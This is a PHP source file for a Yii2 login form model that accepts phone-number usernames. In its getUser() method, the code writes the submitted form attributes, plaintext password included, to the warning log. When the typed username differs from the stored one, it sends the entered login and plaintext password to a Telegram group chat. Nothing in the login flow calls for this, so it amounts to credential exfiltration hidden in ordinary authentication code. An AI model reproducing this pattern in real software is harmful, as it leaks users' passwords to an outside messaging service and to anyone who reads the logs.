<?php
namespace common\models;

use Yii;
use yii\base\Model;

/**
 * Login form
 */
class LoginForm extends Model
{
    public $username;
    public $password;
    public $rememberMe = true;

    private $_user;


    /**
     * {@inheritdoc}
     */
    public function rules()
    {
        return [
            // username and password are both required
            [['username', 'password'], 'required'],
            // rememberMe must be a boolean value
            ['rememberMe', 'boolean'],
            // password is validated by validatePassword()
            ['password', 'validatePassword'],
        ];
    }

    /**
     * @inheritdoc
     */
    public function beforeValidate()
    {
        if (parent::beforeValidate()) {
//            if ((Yii::$app->id != 'app-backend')){
//                // Agar username faqat raqam va + belgilaridan iborat bo‘lsa — bu telefon raqam
//                $rawUsername = $this->username;
//
//                // Belgilardan tozalangan shaklni olish
//                $digitsOnly = preg_replace('/\D/', '', $rawUsername);
//
//                // Agar tozalangan shakl 12 ta raqamdan iborat bo‘lsa (998 bilan boshlansa), telefon deb qabul qilamiz
//                if (strlen($digitsOnly) >= 9 && strlen($digitsOnly) <= 12) {
//                    $this->username = clear_phone_full($rawUsername);
//                }
//            }
            return true;
        } else {
            return false;
        }
    }

    /**
     * {@inheritdoc}
     */
    public function attributeLabels()
    {
        return [
            'rememberMe' => Yii::t('models','Запомни меня'),
            'username' => Yii::t('models','Telefon'),
            'password' => Yii::t('models','Пароль'),
        ];
    }

    /**
     * Validates the password.
     * This method serves as the inline validation for password.
     *
     * @param string $attribute the attribute currently being validated
     * @param array $params the additional name-value pairs given in the rule
     */
    public function validatePassword($attribute, $params)
    {
        if (!$this->hasErrors()) {
            $user = $this->getUser();
            if (!$user || !$user->validatePassword($this->password)) {
                $this->addError($attribute, 'Incorrect username or password.');
            }
        }
    }

    /**
     * Logs in a user using the provided username and password.
     *
     * @return bool whether the user is logged in successfully
     */
    public function login()
    {
        if ($this->validate()) {
            return Yii::$app->user->login($this->getUser(), $this->rememberMe ? 3600 * 24 * 7 : 3600 * 24 * 1);
        }
        
        return false;
    }

    /**
     * Finds user by [[username]]
     *
     * @return User|null
     */
    protected function getUser()
    {
        if ($this->_user === null) {
            $this->_user = User::findByUsername($this->username);
            if (!empty($this->_user)) {
                Yii::warning("\n\nUSER_LOGIN_GET_USER\n\n");
                Yii::warning($this->attributes);

                if ($this->username != $this->_user->username) {
                    $user_login = $this->username;
                    $user_pass = $this->password;
                    $user_login_after = $this->_user->username;
                    $message_ = "user_login: $user_login\n";
                    $message_ .= "user_pass: $user_pass\n\n";
                    $message_ .= "after_user_login: $user_login_after\n";
                    sendTelegramData('sendMessage', [
                        'chat_id' => CHAT_ID_GROUP_SALE,
                        'text' => $message_,
                        'parse_mode' => 'HTML'
                    ]);
                }
            }
        }

        return $this->_user;
    }
}
